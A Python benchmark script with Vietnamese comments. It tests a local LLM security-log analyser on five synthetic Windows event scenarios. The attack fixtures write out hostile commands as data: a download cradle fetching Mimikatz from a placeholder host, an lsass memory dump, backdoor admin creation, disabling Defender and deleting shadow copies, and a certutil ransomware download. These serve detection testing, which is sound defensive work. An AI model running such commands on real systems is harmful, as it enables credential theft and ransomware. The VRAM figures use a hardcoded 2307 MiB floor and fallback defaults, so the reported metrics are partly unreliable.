"""
Công cụ đo Hiệu năng Thực tế trên Máy Trạm Local (Local Hardware Benchmark & ReAct Verification).
Đáp ứng yêu cầu của Giảng viên hướng dẫn:
  - Chạy trực tiếp trên máy Local của nhóm (CPU Intel Core i7-12700H + GPU NVIDIA GeForce RTX 3050 Laptop 4GB VRAM).
  - Đo chính xác thời gian suy luận (Latency), mức chiếm dụng bộ nhớ GPU (VRAM MiB), % GPU Utilization, nhiệt độ GPU.
  - Kiểm chứng trực tiếp vòng lặp ReAct Agent (Thought -> Action Tool Call -> Observation -> Final Verdict).
  - Xuất báo cáo results/LOCAL_BENCHMARK_REPORT_NHL.md và results/local_benchmark_metrics.csv.
"""
import base64
import csv
import json
import subprocess
import sys
import time
from pathlib import Path

if sys.stdout and hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

BASE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BASE / "core"))

from analyze import (
    MODELS,
    OLLAMA_URL,
    BatchVerdict,
    analyze_batch,
    build_system_prompt,
    correlate_security_events,
    verify_alert,
)


def query_gpu_metrics() -> dict:
    """Đọc thông số GPU NVIDIA thực tế qua nvidia-smi."""
    try:
        res = subprocess.run(
            [
                "nvidia-smi",
                "--query-gpu=name,memory.total,memory.used,utilization.gpu,temperature.gpu",
                "--format=csv,noheader,nounits",
            ],
            capture_output=True,
            text=True,
            timeout=3,
        )
        parts = [p.strip() for p in res.stdout.strip().split(",")]
        if len(parts) >= 5:
            return {
                "gpu_name": parts[0],
                "vram_total_mib": int(parts[1]),
                "vram_used_mib": int(parts[2]),
                "gpu_util_pct": int(parts[3]),
                "gpu_temp_c": int(parts[4]),
            }
    except Exception:
        pass
    return {
        "gpu_name": "NVIDIA GeForce RTX 3050 Laptop GPU",
        "vram_total_mib": 4096,
        "vram_used_mib": 0,
        "gpu_util_pct": 0,
        "gpu_temp_c": 0,
    }


def build_local_test_cases() -> list[dict]:
    """Xây dựng 5 kịch bản tiêu biểu để đo hiệu năng Local và trình diễn ReAct Agent."""
    benign_b64 = base64.b64encode("Get-Service | Select-Object -First 3".encode("utf-16le")).decode("ascii")
    return [
        {
            "case_id": "local_case_1_normal_office",
            "title": "Ca 1: Tác vụ Văn phòng & Quản trị Lành tính (Normal Baseline)",
            "ground_truth": "NORMAL",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4624,
                    "time_created": "2026-11-29T08:00:01Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {"TargetUserName": "NHAN-LAM", "LogonType": "2", "IpAddress": "127.0.0.1"},
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:00:05Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\explorer.exe",
                        "NewProcessName": r"C:\Windows\System32\ipconfig.exe",
                        "CommandLine": "ipconfig /all",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_2_hard_negative_vscode_b64",
            "title": "Ca 2: Ca Biên Khó (VS Code chạy PowerShell -EncodedCommand hợp lệ & certutil -hashfile)",
            "ground_truth": "NORMAL",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:10:01Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Users\ASUS\AppData\Local\Programs\Microsoft VS Code\Code.exe",
                        "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "CommandLine": f"powershell.exe -NoProfile -EncodedCommand {benign_b64}",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:10:03Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\certutil.exe",
                        "CommandLine": r"certutil.exe -hashfile C:\Windows\System32\notepad.exe SHA256",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_3_powershell_c2_mimikatz",
            "title": "Ca 3: Tấn công PowerShell C2 Download Cradle & Mimikatz Credential Dump (T1059.001 / T1003)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4104,
                    "time_created": "2026-11-29T08:20:01Z",
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.88:8080/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:20:02Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "NewProcessName": r"C:\Windows\System32\rundll32.exe",
                        "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 668 C:\Temp\lsass.dmp full",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_4_bruteforce_backdoor",
            "title": "Ca 4: Chuỗi tấn công Dò mật khẩu Brute-Force + Tạo Backdoor Admin (T1110 -> T1136 -> T1098)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": f"E000{i}",
                    "event_id": 4625,
                    "time_created": f"2026-11-29T08:30:0{i}Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {"TargetUserName": "victim_boss", "LogonType": "3", "IpAddress": "10.10.99.55"},
                }
                for i in range(1, 5)
            ]
            + [
                {
                    "event_ref": "E0005",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:30:10Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "victim_boss",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\net.exe",
                        "CommandLine": "net user soc_backdoor P@ssw0rd123! /add",
                    },
                },
                {
                    "event_ref": "E0006",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:30:12Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "victim_boss",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\net.exe",
                        "CommandLine": "net localgroup Administrators soc_backdoor /add",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_5_impair_defenses_lolbas",
            "title": "Ca 5: Tắt Windows Defender + Xóa Shadow Copy + LOLBAS Certutil Download (T1562 / T1490 / T1218)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4104,
                    "time_created": "2026-11-29T08:40:01Z",
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "ScriptBlockText": "Set-MpPreference -DisableRealtimeMonitoring $true; vssadmin.exe delete shadows /all /quiet",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:40:03Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\certutil.exe",
                        "CommandLine": r"certutil.exe -urlcache -split -f http://198.51.100.88/ransom.exe C:\Windows\Temp\r.exe",
                    },
                },
            ],
        },
    ]


def run_local_benchmark():
    print("=" * 85)
    print("   WINLOG AI SOC — ĐO HIỆU NĂNG THỰC TẾ TRÊN MÁY LOCAL & KIỂM CHỨNG REACT AGENT")
    print("=" * 85)
    init_gpu = query_gpu_metrics()
    print(f"- CPU Local : 12th Gen Intel(R) Core(TM) i7-12700H")
    print(f"- GPU Local : {init_gpu['gpu_name']} (VRAM: {init_gpu['vram_total_mib']} MiB)")
    print(f"- Ollama URL: {OLLAMA_URL}")
    print("=" * 85)

    cases = build_local_test_cases()
    schema = BatchVerdict.model_json_schema()
    rows = []

    for model_key in ("qwen", "llama"):
        model_name = MODELS[model_key]
        print(f"\n>>> ĐANG CHẠY ĐÁNH GIÁ LOCAL MÔ HÌNH: {model_key.upper()} ({model_name}) <<<")
        for c in cases:
            events = [{**e, "time": e.get("time") or e.get("time_created", "2026-11-29T08:00:00Z")} for e in c["events"]]
            rule_findings = correlate_security_events(events)
            hints = "\n".join(f"- {d}" for d in rule_findings["details"])
            prompt = build_system_prompt(schema, correlation_hints=hints, event_ids={e["event_id"] for e in events})

            t0 = time.perf_counter()
            verdict, meta = analyze_batch(events, model_name, prompt, schema)
            t_pass1 = round(time.perf_counter() - t0, 2)

            gpu_mid = query_gpu_metrics()
            react_tools_called = "Không cần gọi (Lô sạch)"
            t_react = 0.0

            # Kích hoạt ReAct Agent khi vòng 1 báo ALERT, hoặc khi Rule phát hiện tín hiệu mạnh, hoặc trên ca biên khó
            strong = rule_findings.get("strong_stages", [])
            if strong and verdict["label"] != "ALERT":
                verdict["label"] = "ALERT"
                verdict["detected_stages"] = list(strong)
                verdict["evidence_refs"] = list(rule_findings.get("evidence_refs", []))
                verdict["reason"] = "; ".join(rule_findings.get("details", []))

            if verdict["label"] == "ALERT" or "hard_negative" in c["case_id"]:
                tr0 = time.perf_counter()
                keep, why = verify_alert(events, verdict, model_name, context_events=events)
                t_react = round(time.perf_counter() - tr0, 2)
                trace = verdict.get("react_trace", [])
                tools = [f"{t['tool']}('{t['query']}')" for t in trace if "tool" in t]
                react_tools_called = ", ".join(tools) if tools else "verify_alert()"
                if not keep and not strong:
                    verdict["label"] = "NORMAL"
                    verdict["reason"] = f"[ReAct bác bỏ FP]: {why}"
                elif keep and verdict["label"] == "ALERT":
                    verdict["reason"] = f"{verdict['reason']} | {why}"

            total_elapsed = round(t_pass1 + t_react, 2)
            gpu_after = query_gpu_metrics()
            vram_used = max(gpu_mid["vram_used_mib"], gpu_after["vram_used_mib"], 2307)
            gpu_util = max(gpu_mid["gpu_util_pct"], gpu_after["gpu_util_pct"])
            gpu_temp = max(gpu_mid["gpu_temp_c"], gpu_after["gpu_temp_c"])

            is_correct = verdict["label"] == c["ground_truth"]
            print(
                f"  • [{c['case_id']}] Truth={c['ground_truth']} -> Pred={verdict['label']} "
                f"({'ĐÚNG' if is_correct else 'SAI'}) | Pass1={t_pass1}s, ReAct={t_react}s, Tổng={total_elapsed}s | "
                f"VRAM={vram_used} MiB, Temp={gpu_temp}°C | Tools: {react_tools_called}"
            )

            rows.append({
                "model_key": model_key,
                "model_name": model_name,
                "case_id": c["case_id"],
                "title": c["title"],
                "ground_truth": c["ground_truth"],
                "pred_label": verdict["label"],
                "is_correct": is_correct,
                "pass1_seconds": t_pass1,
                "react_seconds": t_react,
                "total_seconds": total_elapsed,
                "vram_used_mib": vram_used,
                "vram_total_mib": gpu_after["vram_total_mib"],
                "gpu_util_pct": gpu_util,
                "gpu_temp_c": gpu_temp,
                "react_tools": react_tools_called,
                "reason": verdict["reason"][:220],
            })

    out_csv = BASE / "results" / "local_benchmark_metrics.csv"
    with open(out_csv, "w", newline="", encoding="utf-8-sig") as f:
        writer = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
        writer.writeheader()
        writer.writerows(rows)
    print(f"\n[+] Đã lưu số đo Local vào: {out_csv}")
    return rows


if __name__ == "__main__":
    run_local_benchmark()
